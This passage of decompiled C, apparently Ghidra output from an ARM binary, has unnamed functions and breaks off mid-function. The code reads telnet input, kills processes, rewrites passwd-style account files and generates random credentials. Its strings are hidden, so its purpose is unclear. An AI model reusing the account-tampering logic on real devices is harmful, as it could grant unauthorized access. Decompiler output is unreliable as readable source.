            if (iVar7 < 0) goto LAB_00018b90;
            iVar12 = FUN_0004cfe0(iVar7,auStack_1fc,0xff);
            FUN_0004ce30(iVar7);
            if (iVar12 < 1) goto LAB_00018b90;
            auStack_1fc[iVar12] = 0;
            iVar7 = FUN_00048388(auStack_1fc,DAT_00018eb8);
            if (iVar7 == 0) goto LAB_00018b90;
          }
LAB_00018d98:
          FUN_0004178c(iVar6,9);
          bVar2 = true;
        }
      }
    }
    goto LAB_00018b90;
  }
  FUN_000424bc(iVar5);
  if (bVar2) {
    FUN_0004c680(150000);
    uVar9 = FUN_0001894c(sVar1);
    *(undefined4 *)(iVar10 + param_1) = uVar9;
  }
LAB_00018a4c:
  iVar10 = iVar10 + 4;
  iVar13 = iVar13 + 2;
  if (iVar10 == 0xc) {
    return;
  }
  goto LAB_00018a40;
}

// ---------------------------------------------------------
// Function: FUN_00018ebc @ 00018ebc
// ---------------------------------------------------------

uint FUN_00018ebc(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  undefined1 auStack_1018 [4096];
  
  iVar1 = FUN_0004cec0(param_1,0);
  if (-1 < iVar1) {
    iVar2 = FUN_0004cec0(param_2,0x241,0x180);
    if (iVar2 < 0) {
      FUN_0004ce30(iVar1);
    }
    else {
      do {
        uVar3 = FUN_0004cfe0(iVar1,auStack_1018,0x1000);
        if ((int)uVar3 < 1) {
          FUN_0004ce30(iVar1,auStack_1018,uVar3);
          FUN_0004ce30(iVar2);
          return ~uVar3 >> 0x1f;
        }
        uVar4 = FUN_0004cf50(iVar2);
      } while (uVar3 == uVar4);
      FUN_0004ce30(iVar1);
      FUN_0004ce30(iVar2);
      FUN_00042194(param_2);
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00018f78 @ 00018f78
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x000190b8) */

bool FUN_00018f78(undefined4 param_1,undefined4 param_2)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  
  iVar2 = FUN_00044828(param_1,DAT_000190c4);
  iVar3 = FUN_00044828(param_2,DAT_000190c4);
  if (iVar3 == 0 || iVar2 == 0) {
    if (iVar2 != 0) {
      FUN_000444bc(iVar2);
    }
    if (iVar3 == 0) {
      bVar1 = false;
    }
    else {
      FUN_000444bc(iVar3);
      bVar1 = false;
    }
  }
  else {
    do {
      if (*(int *)(iVar2 + 0x34) == 0) {
        uVar4 = FUN_00046b20(iVar2);
        if (*(int *)(iVar3 + 0x34) == 0) goto LAB_0001904c;
LAB_00019000:
        pbVar6 = *(byte **)(iVar3 + 0x10);
        if (pbVar6 < *(byte **)(iVar3 + 0x18)) {
          uVar5 = (uint)*pbVar6;
          *(byte **)(iVar3 + 0x10) = pbVar6 + 1;
        }
        else {
          uVar5 = FUN_00047750(iVar3);
        }
        if (uVar4 != uVar5) {
LAB_00019060:
          FUN_000444bc(iVar2);
          FUN_000444bc(iVar3);
          return uVar4 == uVar5;
        }
      }
      else {
        pbVar6 = *(byte **)(iVar2 + 0x10);
        if (pbVar6 < *(byte **)(iVar2 + 0x18)) {
          uVar4 = (uint)*pbVar6;
          *(byte **)(iVar2 + 0x10) = pbVar6 + 1;
        }
        else {
          uVar4 = FUN_00047750(iVar2);
        }
        if (*(int *)(iVar3 + 0x34) != 0) goto LAB_00019000;
LAB_0001904c:
        uVar5 = FUN_00046b20(iVar3);
        if (uVar4 != uVar5) goto LAB_00019060;
      }
    } while (uVar4 != 0xffffffff);
    FUN_000444bc(iVar2);
    FUN_000444bc(iVar3);
    bVar1 = true;
  }
  return bVar1;
}

// ---------------------------------------------------------
// Function: FUN_000190c8 @ 000190c8
// ---------------------------------------------------------

void FUN_000190c8(int param_1,undefined4 param_2,int param_3,uint param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined1 *puVar4;
  char *pcVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  int iVar9;
  int iVar10;
  char *pcVar11;
  undefined1 auStack_6f0 [1024];
  undefined1 auStack_2f0 [356];
  undefined1 auStack_18c [360];
  
  if (((param_1 != 0) &&
      (iVar1 = FUN_00044878(auStack_18c,0x164,DAT_000193d8,param_1), iVar1 < 0x164)) &&
     (iVar1 = FUN_00044828(param_1,DAT_000193dc), iVar1 != 0)) {
    iVar2 = FUN_00044828(auStack_18c,DAT_000193e0);
    if (iVar2 == 0) {
      FUN_000444bc(iVar1);
    }
    else {
      while (iVar3 = FUN_00046c64(auStack_6f0,0x400,iVar1), iVar3 != 0) {
        while( true ) {
          iVar3 = FUN_00047df0(auStack_6f0,10);
          if ((iVar3 == 0) && (iVar3 = FUN_000467d8(iVar1), iVar3 == 0)) {
            FUN_000444bc(iVar1);
            FUN_000444bc(iVar2);
            FUN_00042194(auStack_18c);
            return;
          }
          puVar4 = (undefined1 *)FUN_00047df0(auStack_6f0,0x3a);
          if (puVar4 == (undefined1 *)0x0) break;
          pcVar11 = puVar4 + 1;
          pcVar5 = (char *)FUN_00047df0(pcVar11,0x3a);
          if (pcVar5 == (char *)0x0) break;
          iVar6 = FUN_00047df0(pcVar5 + 1,0x3a);
          iVar3 = DAT_000193e4;
          iVar10 = (int)puVar4 - (int)auStack_6f0;
          iVar9 = 0;
          do {
            uVar8 = *(undefined4 *)(iVar9 + iVar3);
            iVar7 = FUN_00047ca0(uVar8);
            iVar9 = iVar9 + 4;
            if ((iVar10 == iVar7) && (iVar7 = FUN_00048014(auStack_6f0,uVar8,iVar10), iVar7 == 0)) {
              iVar3 = 1;
              goto joined_r0x00019214;
            }
          } while (iVar9 != 0x30);
          iVar3 = 0;
joined_r0x00019214:
          if (((iVar10 == 4) && (iVar9 = FUN_00048014(auStack_6f0,DAT_000193f0,4), iVar9 == 0)) &&
             (iVar3 = 1 - param_4, 1 < param_4)) {
            iVar3 = 0;
          }
          if (((((iVar6 == 0 || (iVar3 != 0 || param_3 != 0)) || (*(char *)(iVar6 + 1) != '0')) ||
               (*(char *)(iVar6 + 2) != ':')) && (iVar3 == 0)) ||
             (((pcVar11 == pcVar5 || (*pcVar11 == '!')) || (*pcVar11 == '*')))) break;
          *puVar4 = 0;
          FUN_00044848(iVar2,DAT_000193e8,auStack_6f0,pcVar5);
          iVar3 = FUN_00046c64(auStack_6f0,0x400,iVar1);
          if (iVar3 == 0) goto LAB_000192a4;
        }
        FUN_00046d80(auStack_6f0,iVar2);
      }
LAB_000192a4:
      FUN_000444bc(iVar1);
      FUN_000444bc(iVar2);
      iVar1 = FUN_00018f78(param_1,auStack_18c);
      if (iVar1 == 0) {
        iVar1 = FUN_00044878(auStack_2f0,0x164,DAT_000193ec,param_1);
        if ((iVar1 < 0x164) && (iVar1 = FUN_000412c4(auStack_2f0,0), iVar1 != 0)) {
          FUN_00018ebc(param_1,auStack_2f0);
        }
        iVar1 = FUN_00041cfc(auStack_18c,param_1);
        if (iVar1 == 0) {
          FUN_0004133c(param_1,param_2);
          return;
        }
      }
      FUN_00042194(auStack_18c);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000193f4 @ 000193f4
// ---------------------------------------------------------

void FUN_000193f4(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = FUN_0004c740();
  if (iVar1 == 0) {
    iVar1 = FUN_0004cec0(DAT_000194cc,2);
    if (-1 < iVar1) {
      FUN_000413c0(iVar1,0);
      FUN_000413c0(iVar1,1);
      FUN_000413c0(iVar1,2);
      if (2 < iVar1) {
        FUN_0004ce30(iVar1);
      }
    }
    FUN_0004bedc(param_1,param_2);
                    /* WARNING: Subroutine does not return */
    FUN_0004125c(0x7f);
  }
  if (-1 < iVar1) {
    iVar3 = 0;
    do {
      iVar2 = FUN_00042258(iVar1,0,1);
      if (iVar1 == iVar2) {
        return;
      }
      iVar3 = iVar3 + 1;
      FUN_0004c680(100000);
    } while (iVar3 != 0x32);
    FUN_0004178c(iVar1,9);
    FUN_00042258(iVar1,0,0);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000194d0 @ 000194d0
// ---------------------------------------------------------

void FUN_000194d0(undefined4 param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  int *piVar3;
  uint uVar4;
  undefined4 local_20;
  undefined2 local_1c;
  undefined2 local_1a;
  
  uVar1 = FUN_00047ca0(param_2);
  if (uVar1 != 0) {
    uVar4 = 0;
    do {
      iVar2 = FUN_00049d30(param_1,param_2 + uVar4,uVar1 - uVar4,0x4000);
      if (iVar2 < 1) {
        if (iVar2 == 0) {
          return;
        }
        piVar3 = (int *)FUN_00042ab8();
        iVar2 = *piVar3;
        if ((iVar2 != 0xb && iVar2 != 4) && (iVar2 != 0xb)) {
          return;
        }
        local_1c = 4;
        local_1a = 0;
        local_20 = param_1;
        iVar2 = FUN_00041968(&local_20,1,500);
        if (iVar2 < 1) {
          return;
        }
      }
      else {
        uVar4 = uVar4 + iVar2;
      }
    } while (uVar4 < uVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00019584 @ 00019584
// ---------------------------------------------------------

int FUN_00019584(undefined4 param_1,int param_2,int param_3,int param_4,int *param_5)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  byte abStack_74 [64];
  undefined4 local_34;
  undefined2 local_30;
  undefined2 local_2e;
  undefined1 local_2b;
  undefined1 local_2a;
  byte local_29;
  
  iVar2 = FUN_000420dc(0);
  iVar2 = ((int)((longlong)DAT_000197dc * (longlong)param_4 >> 0x26) - (param_4 >> 0x1f)) + 1 +
          iVar2;
  iVar8 = 0;
  do {
    while( true ) {
      while( true ) {
        if (param_3 + -1 <= iVar8) {
          *(undefined1 *)(param_2 + iVar8) = 0;
          if (iVar8 < 1) {
            return -1;
          }
          return iVar8;
        }
        local_30 = 1;
        local_2e = 0;
        local_34 = param_1;
        iVar3 = FUN_00041968(&local_34,1,0xfa);
        if (-1 < iVar3) break;
        piVar4 = (int *)FUN_00042ab8();
        if ((*piVar4 != 4) && (iVar3 = FUN_000420dc(0), iVar2 <= iVar3)) {
          return -1;
        }
      }
      if (iVar3 != 0) break;
      iVar3 = FUN_000420dc(0);
      if (iVar2 <= iVar3) {
        return -1;
      }
    }
    iVar3 = FUN_00049af4(param_1,abStack_74,0x40,0);
    if (iVar3 < 1) {
      return -1;
    }
    iVar7 = 0;
    do {
      iVar5 = *param_5;
      bVar1 = abStack_74[iVar7];
      uVar6 = (uint)bVar1;
      if (iVar5 == 1) {
        if (uVar6 == 0xff) {
          *param_5 = 0;
        }
        else if (uVar6 == 0xfa) {
          *param_5 = 3;
        }
        else {
          if (3 < (uVar6 + 5 & 0xff)) goto LAB_00019714;
          param_5[1] = uVar6;
          *param_5 = 2;
        }
      }
      else if (iVar5 == 2) {
        if (uVar6 != 3) {
          iVar5 = param_5[1];
          if (iVar5 == 0xfb || iVar5 == 0xfd) {
            if (iVar5 == 0xfb) {
              local_2a = 0xfe;
            }
            else {
              local_2a = 0xfc;
            }
            local_2b = 0xff;
            local_29 = bVar1;
            FUN_00049d30(param_1,&local_2b,3,0x4000);
          }
        }
LAB_00019714:
        *param_5 = 0;
      }
      else if (iVar5 == 3) {
        if (uVar6 == 0xff) {
          *param_5 = 4;
        }
      }
      else if (iVar5 == 4) {
        if (uVar6 == 0xf0) {
          iVar5 = 0;
        }
        else {
          iVar5 = 3;
        }
        *param_5 = iVar5;
      }
      else if (uVar6 == 0xff) {
        *param_5 = 1;
      }
      else {
        if (uVar6 == 10) {
          *(undefined1 *)(param_2 + iVar8) = 0;
          return iVar8;
        }
        if (uVar6 != 0xd) {
          if (uVar6 == 0x7f || uVar6 == 8) {
            if (0 < iVar8) {
              iVar8 = iVar8 + -1;
            }
          }
          else if (uVar6 - 0x20 < 0x5f) {
            *(byte *)(iVar8 + param_2) = bVar1;
            iVar8 = iVar8 + 1;
          }
        }
      }
      iVar7 = iVar7 + 1;
    } while (iVar7 != iVar3);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_000197e0 @ 000197e0
// ---------------------------------------------------------

undefined4
FUN_000197e0(int param_1,int *param_2,int param_3,int param_4,char param_5,char param_6,
            undefined4 param_7)

{
  char cVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  char cVar8;
  uint uVar9;
  char *pcVar10;
  int *piVar11;
  int iVar12;
  int iVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  char local_6f0;
  char local_6ef [1023];
  undefined1 auStack_2f0 [356];
  undefined1 auStack_18c [360];
  
  if (((param_4 == 0 || param_1 == 0) ||
      (iVar3 = FUN_00044878(auStack_18c,0x164,DAT_00019c30,param_1), 0x163 < iVar3)) ||
     (iVar3 = FUN_00044828(param_1,DAT_00019c34), iVar3 == 0)) {
    uVar2 = 0;
  }
  else {
    iVar4 = FUN_00044828(auStack_18c,DAT_00019c38);
    if (iVar4 == 0) {
      FUN_000444bc(iVar3);
      uVar2 = 0;
    }
    else {
      if (param_5 != '\0') {
        FUN_00046d80(param_4,iVar4);
      }
LAB_000198a8:
      iVar5 = FUN_00046c64(&local_6f0,0x400,iVar3);
      while (iVar5 != 0) {
        iVar5 = FUN_00047df0(&local_6f0,10);
        if ((iVar5 == 0) && (iVar5 = FUN_000467d8(iVar3), iVar5 == 0)) {
          FUN_000444bc(iVar3);
          FUN_000444bc(iVar4);
          FUN_00042194(auStack_18c);
          return 0;
        }
        cVar1 = local_6f0;
        if (0 < param_3) {
          bVar14 = local_6f0 == '\t';
          bVar15 = local_6f0 == ' ';
          iVar5 = 0;
          piVar11 = param_2;
          do {
            if (param_6 == '\0') {
              iVar12 = *piVar11;
              pcVar10 = &local_6f0;
              cVar8 = cVar1;
              if (bVar14 || bVar15) {
                do {
                  pcVar10 = pcVar10 + 1;
                  cVar8 = *pcVar10;
                } while (cVar8 == '\t' || cVar8 == ' ');
              }
              if (((cVar8 != '\0' && cVar8 != '#') && (iVar6 = 0, cVar8 != '\r')) && (cVar8 != '\n')
                 ) {
                iVar13 = FUN_00047ca0(iVar12);
                if (iVar13 != 0) {
                  do {
                    uVar7 = (uint)(byte)pcVar10[iVar6];
                    uVar9 = (uint)*(byte *)(iVar6 + iVar12);
                    if (uVar7 - 0x41 < 0x1a) {
                      uVar7 = uVar7 + 0x20 & 0xff;
                    }
                    if (uVar9 - 0x41 < 0x1a) {
                      uVar9 = uVar9 + 0x20 & 0xff;
                    }
                    iVar6 = iVar6 + 1;
                    if (uVar7 != uVar9) goto LAB_000199f4;
                  } while (iVar6 != iVar13);
                }
                cVar8 = pcVar10[iVar13];
                if (cVar8 == ' ' || cVar8 == '\0') {
                  bVar16 = true;
                }
                else {
                  bVar16 = cVar8 == '\t';
                }
LAB_000199e8:
                if (bVar16) goto LAB_000198a8;
              }
            }
            else {
              iVar12 = *piVar11;
              pcVar10 = &local_6f0;
              if (bVar14 || bVar15) {
                do {
                  pcVar10 = pcVar10 + 1;
                } while (*pcVar10 == '\t' || *pcVar10 == ' ');
              }
              iVar6 = FUN_00048014(pcVar10,DAT_00019c3c,6);
              if (iVar6 == 0) {
                cVar8 = pcVar10[6];
                pcVar10 = pcVar10 + 6;
                if (cVar8 == ' ' || cVar8 == '\t') {
                  if (cVar8 == '\t' || cVar8 == ' ') {
                    do {
                      pcVar10 = pcVar10 + 1;
                      cVar8 = *pcVar10;
                    } while (cVar8 == '\t' || cVar8 == ' ');
                  }
                  if (((cVar8 == '\0' || cVar8 == '#') || (cVar8 == '\r')) || (cVar8 == '\n')) {
LAB_000199e4:
                    bVar16 = false;
                  }
                  else {
                    iVar6 = FUN_00047ca0(iVar12);
                    if (iVar6 != 0) {
                      iVar13 = 0;
                      do {
                        uVar7 = (uint)(byte)pcVar10[iVar13];
                        uVar9 = (uint)*(byte *)(iVar13 + iVar12);
                        if (uVar7 - 0x41 < 0x1a) {
                          uVar7 = uVar7 + 0x20 & 0xff;
                        }
                        if (uVar9 - 0x41 < 0x1a) {
                          uVar9 = uVar9 + 0x20 & 0xff;
                        }
                        iVar13 = iVar13 + 1;
                        if (uVar7 != uVar9) goto LAB_000199e4;
                      } while (iVar13 != iVar6);
                    }
                    cVar8 = pcVar10[iVar6];
                    if (cVar8 == ' ' || cVar8 == '\0') {
                      bVar16 = true;
                    }
                    else if (cVar8 == '\t') {
                      bVar16 = true;
                    }
                    else {
                      bVar16 = false;
                    }
                  }
                  goto LAB_000199e8;
                }
              }
            }
LAB_000199f4:
            iVar5 = iVar5 + 1;
            piVar11 = piVar11 + 1;
          } while (iVar5 != param_3);
        }
        FUN_00046d80(&local_6f0,iVar4);
        iVar5 = FUN_00046c64(&local_6f0,0x400,iVar3);
      }
      if (param_5 == '\0') {
        FUN_00046d80(param_4,iVar4);
      }
      FUN_000444bc(iVar3);
      FUN_000444bc(iVar4);
      iVar3 = FUN_00018f78(param_1,auStack_18c);
      if (iVar3 == 0) {
        iVar3 = FUN_00044878(auStack_2f0,0x164,DAT_00019c40,param_1);
        if ((iVar3 < 0x164) && (iVar3 = FUN_000412c4(auStack_2f0,0), iVar3 != 0)) {
          FUN_00018ebc(param_1,auStack_2f0);
        }
        iVar3 = FUN_00041cfc(auStack_18c,param_1);
        if (iVar3 == 0) {
          FUN_0004133c(param_1,param_7);
          uVar2 = 1;
        }
        else {
          FUN_00042194(auStack_18c);
          uVar2 = 0;
        }
      }
      else {
        FUN_00042194(auStack_18c);
        uVar2 = 0;
      }
    }
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_00019c44 @ 00019c44
// ---------------------------------------------------------

void FUN_00019c44(void)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_168 [340];
  int local_14 [2];
  
  iVar2 = *DAT_00019cf4;
  if (*DAT_00019cf4 < 1) {
    local_14[0] = 0;
    pcVar1 = (char *)FUN_0002ef5c();
    if ((pcVar1 != (char *)0x0) && (*pcVar1 != '\0')) {
      FUN_00044878(auStack_168,0x154,DAT_00019cfc,pcVar1,DAT_00019cf8);
      iVar2 = FUN_00044828(auStack_168,DAT_00019d00);
      if (iVar2 != 0) {
        iVar3 = FUN_00046700(iVar2,DAT_00019d04,local_14);
        if (iVar3 != 1) {
          local_14[0] = 0;
        }
        FUN_000444bc(iVar2);
        iVar2 = local_14[0];
        if (1 < local_14[0]) goto LAB_00019c5c;
      }
    }
    iVar2 = -1;
  }
LAB_00019c5c:
  FUN_00018798(iVar2);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00019d08 @ 00019d08
// ---------------------------------------------------------

uint FUN_00019d08(int param_1)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined1 auStack_1fc [340];
  undefined1 auStack_a8 [5];
  undefined1 auStack_a3 [127];
  
  if (((param_1 != 0) && (pcVar1 = (char *)FUN_0002ef5c(), pcVar1 != (char *)0x0)) &&
     (*pcVar1 != '\0')) {
    FUN_00044878(auStack_1fc,0x154,DAT_00019e70,pcVar1,DAT_00019e6c);
    iVar2 = FUN_00044828(auStack_1fc,DAT_00019e74);
    if (iVar2 != 0) {
      FUN_00047be0(param_1,0,0x21);
      uVar4 = 0;
      uVar5 = 0;
      while( true ) {
        iVar3 = FUN_00046c64(auStack_a8,0x80,iVar2);
        if (iVar3 == 0) break;
        iVar3 = FUN_00048014(auStack_a8);
        if (iVar3 == 0) {
          iVar3 = FUN_00047f04(auStack_a3,DAT_00019e80);
          if (iVar3 - 1U < 0xf) {
            thunk_FUN_0003cfdc(param_1,auStack_a3,iVar3);
            uVar5 = 1;
            *(undefined1 *)(param_1 + iVar3) = 0;
          }
        }
        else {
          iVar3 = FUN_00048014(auStack_a8,DAT_00019e7c,5);
          if (iVar3 == 0) {
            iVar3 = FUN_00047f04(auStack_a3,DAT_00019e80);
            if (iVar3 - 1U < 0x10) {
              thunk_FUN_0003cfdc(param_1 + 0x10,auStack_a3,iVar3);
              uVar4 = 1;
              *(undefined1 *)(iVar3 + param_1 + 0x10) = 0;
            }
          }
        }
      }
      FUN_000444bc(iVar2,DAT_00019e78,5);
      return uVar5 & uVar4;
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00019e84 @ 00019e84
// ---------------------------------------------------------

void FUN_00019e84(int param_1)

{
  int iVar1;
  char *pcVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  undefined1 auStack_1cd [340];
  undefined1 auStack_79 [64];
  undefined1 auStack_39 [16];
  undefined1 auStack_29 [21];
  
  iVar1 = FUN_00019d08();
  if (iVar1 == 0) {
    FUN_00047be0(param_1,0,0x21);
    FUN_00044878(param_1,0x10,DAT_0001a018);
    uVar3 = FUN_00033818();
    iVar1 = DAT_0001a020;
    iVar4 = (int)((ulonglong)uVar3 * (ulonglong)DAT_0001a01c >> 0x20);
    *(undefined1 *)(param_1 + 0x10) =
         *(undefined1 *)(DAT_0001a020 + uVar3 + (iVar4 + (uVar3 - iVar4 >> 1) >> 5) * -0x39);
    iVar4 = param_1 + 1;
    iVar6 = 1;
    do {
      uVar3 = FUN_00033818();
      iVar5 = (int)((ulonglong)uVar3 * (ulonglong)DAT_0001a01c >> 0x20);
      iVar6 = iVar6 + 1;
      *(undefined1 *)(iVar4 + 0x10) =
           *(undefined1 *)(iVar1 + uVar3 + (iVar5 + (uVar3 - iVar5 >> 1) >> 5) * -0x39);
      iVar4 = iVar4 + 1;
    } while (iVar6 != 0xe);
    *(undefined1 *)(param_1 + 0x1e) = 0;
  }
  iVar1 = FUN_00019d08(auStack_39);
  if ((((iVar1 == 0) || (iVar1 = FUN_00047c80(auStack_39,param_1), iVar1 != 0)) ||
      (iVar1 = FUN_00047c80(auStack_29,param_1 + 0x10), iVar1 != 0)) &&
     ((pcVar2 = (char *)FUN_0002ef5c(), pcVar2 != (char *)0x0 && (*pcVar2 != '\0')))) {
    FUN_00044878(auStack_1cd,0x154,DAT_0001a010,pcVar2,DAT_0001a00c);
    FUN_00044878(auStack_79,0x40,DAT_0001a014,param_1,param_1 + 0x10);
    FUN_00018860(auStack_1cd,auStack_79,0x180);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001a024 @ 0001a024
// ---------------------------------------------------------

undefined4 FUN_0001a024(void)

{
  undefined4 uVar1;
  undefined4 uVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined1 auStack_2c8 [512];
  undefined1 auStack_c8 [96];
  undefined1 auStack_68 [64];
  undefined4 local_28;
  undefined4 local_24;
  int local_20;
  undefined1 local_19;
  
  FUN_00019e84();
  FUN_00044878(auStack_c8,0x60,DAT_0001a370,DAT_0001a36c);
  FUN_00018860(DAT_0001a374,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a378,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a37c,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a380,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a384,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a388,auStack_c8,0x1a4);
  FUN_00018860(DAT_0001a390,DAT_0001a38c,0x1ed);
  iVar3 = FUN_0004b584(DAT_0001a394);
  uVar8 = DAT_0001a39c;
  if (iVar3 != 0) {
    iVar3 = 1;
  }
  FUN_000190c8(DAT_0001a398,0x180,1,iVar3);
  FUN_000190c8(DAT_0001a3a0,0x1a4,0,iVar3);
  iVar3 = FUN_000412c4(uVar8,4);
  uVar1 = DAT_0001a3a4;
  if (((iVar3 == 0) ||
      (iVar3 = FUN_000412c4(DAT_0001a3a4,4), uVar2 = DAT_0001a3a8, uVar8 = uVar1, iVar3 == 0)) ||
     (iVar3 = FUN_000412c4(DAT_0001a3a8,4), uVar8 = uVar2, iVar3 == 0)) {
    iVar3 = FUN_000197e0(uVar8,DAT_0001a3d4,6,DAT_0001a3d8,1,0,0x180);
    uVar1 = DAT_0001a3dc;
    uVar8 = DAT_0001a3d0;
    if (iVar3 != 0) {
      local_28 = DAT_0001a3dc;
      local_24 = DAT_0001a3d0;
      local_20 = 0;
      iVar3 = FUN_000412c4(DAT_0001a3dc,1);
      if (iVar3 == 0) {
        FUN_000193f4(uVar1,&local_28);
      }
      uVar1 = DAT_0001a3e0;
      local_24 = uVar8;
      local_20 = 0;
      local_28 = DAT_0001a3e0;
      iVar3 = FUN_000412c4(DAT_0001a3e0,1);
      if (iVar3 == 0) {
        FUN_000193f4(uVar1,&local_28);
      }
    }
  }
  iVar3 = FUN_000412c4(DAT_0001a3ac,4);
  if (iVar3 == 0) {
    iVar5 = FUN_000197e0(DAT_0001a3ac,DAT_0001a3c4,3,DAT_0001a3c8,0,1,0x180);
    uVar8 = DAT_0001a3cc;
    if (iVar5 != 0) {
      local_24 = DAT_0001a3d0;
      local_28 = DAT_0001a3cc;
      local_20 = iVar3;
      iVar3 = FUN_000412c4(DAT_0001a3cc,1);
      if (iVar3 == 0) {
        FUN_000193f4(uVar8,&local_28);
      }
    }
  }
  iVar3 = FUN_0004b584(DAT_0001a3b0);
  if (((iVar3 != 0) && (uVar4 = FUN_00047ca0(), 0xf < uVar4)) && (uVar4 < 0x1f5)) {
    FUN_00041868(DAT_0001a3b4,0x1c0);
    FUN_00041868(DAT_0001a3b8,0x1c0);
    FUN_00044878(auStack_68,0x40,DAT_0001a3bc);
    iVar5 = FUN_00044828(auStack_68,DAT_0001a3c0);
    if (iVar5 == 0) {
LAB_0001a270:
      iVar5 = FUN_0004cec0(auStack_68,0x441,0x180);
      if (-1 < iVar5) {
        uVar7 = FUN_0004cf50(iVar5,iVar3,uVar4);
        if (uVar7 == uVar4) {
          local_19 = 10;
          FUN_0004cf50(iVar5,&local_19,1);
        }
        FUN_0004ce30(iVar5);
        FUN_0004133c(auStack_68,0x180);
      }
    }
    else {
      do {
        iVar6 = FUN_00046c64(auStack_2c8,0x200,iVar5);
        if (iVar6 == 0) {
          FUN_000444bc(iVar5,iVar3,uVar4);
          goto LAB_0001a270;
        }
        iVar6 = FUN_00048014(auStack_2c8);
      } while (iVar6 != 0);
      FUN_000444bc(iVar5);
    }
  }
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_0001a3e4 @ 0001a3e4
// ---------------------------------------------------------

undefined4 FUN_0001a3e4(uint param_1)

{
  int *piVar1;
  int *piVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  undefined1 auStack_178 [340];
  int local_24;
  
  iVar3 = FUN_000420dc(0);
  piVar2 = DAT_0001a5dc;
  piVar1 = DAT_0001a5d8;
  if (((-1 < *DAT_0001a5d8) && (iVar3 - *DAT_0001a5dc < 5)) && (*DAT_0001a5dc <= iVar3))
  goto LAB_0001a458;
  local_24 = 0;
  pcVar4 = (char *)FUN_0002ef5c();
  if ((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) {
LAB_0001a440:
    iVar5 = -1;
  }
  else {
    FUN_00044878(auStack_178,0x154,DAT_0001a5e8,pcVar4,DAT_0001a5e4);
    iVar5 = FUN_00044828(auStack_178,DAT_0001a5ec);
    if (iVar5 == 0) goto LAB_0001a440;
    iVar8 = FUN_00046700(iVar5,DAT_0001a5f0,&local_24);
    if (iVar8 != 1) {
      local_24 = 0;
    }
    FUN_000444bc(iVar5);
    iVar5 = local_24;
    if (local_24 < 2) goto LAB_0001a440;
  }
  iVar5 = FUN_00018798(iVar5);
  if (iVar5 == 0) {
    *piVar1 = 0;
  }
  else {
    pcVar4 = (char *)FUN_0002ef5c();
    if ((pcVar4 != (char *)0x0) && (*pcVar4 != '\0')) {
      FUN_00044878(auStack_178,0x154,DAT_0001a5e8,pcVar4,DAT_0001a5f4);
      iVar5 = FUN_00044828(auStack_178,DAT_0001a5ec);
      if (iVar5 != 0) {
        iVar8 = 0;
        do {
          iVar7 = FUN_00046700(iVar5,DAT_0001a5f8,&local_24);
          if (iVar7 != 1) break;
          if (local_24 - 1U < 0xffff) {
            DAT_0001a5e0[iVar8] = (ushort)local_24;
            iVar8 = iVar8 + 1;
          }
        } while (iVar8 < 8);
        FUN_000444bc(iVar5);
        *piVar1 = iVar8;
        goto LAB_0001a454;
      }
    }
    *piVar1 = 0;
  }
LAB_0001a454:
  *piVar2 = iVar3;
LAB_0001a458:
  if (*piVar1 < 1) {
LAB_0001a498:
    uVar6 = 0;
  }
  else {
    if (*DAT_0001a5e0 != param_1) {
      iVar3 = 0;
      do {
        iVar3 = iVar3 + 1;
        if (iVar3 == *piVar1) goto LAB_0001a498;
      } while (DAT_0001a5e0[iVar3] != param_1);
    }
    uVar6 = 1;
  }
  return uVar6;
}

// ---------------------------------------------------------
// Function: FUN_0001a5fc @ 0001a5fc
// ---------------------------------------------------------

void FUN_0001a5fc(void)

{
  char *pcVar1;
  byte *pbVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  undefined4 uVar6;
  uint uVar7;
  int iVar8;
  int *piVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  byte *pbVar14;
  uint uVar15;
  bool bVar16;
  char *local_32c;
  undefined1 auStack_324 [340];
  uint local_1d0 [32];
  byte local_14d [63];
  char acStack_10e [65];
  byte abStack_cd [16];
  byte local_bd [17];
  int local_ac [8];
  undefined1 auStack_8c [32];
  int local_6c;
  int local_68;
  int local_64;
  uint local_60 [6];
  byte *local_48;
  undefined4 local_44;
  undefined2 local_40;
  undefined2 local_3e;
  int local_3c [2];
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  iVar3 = FUN_0004b584(DAT_0001b2ec);
  if (iVar3 != 0) {
    return;
  }
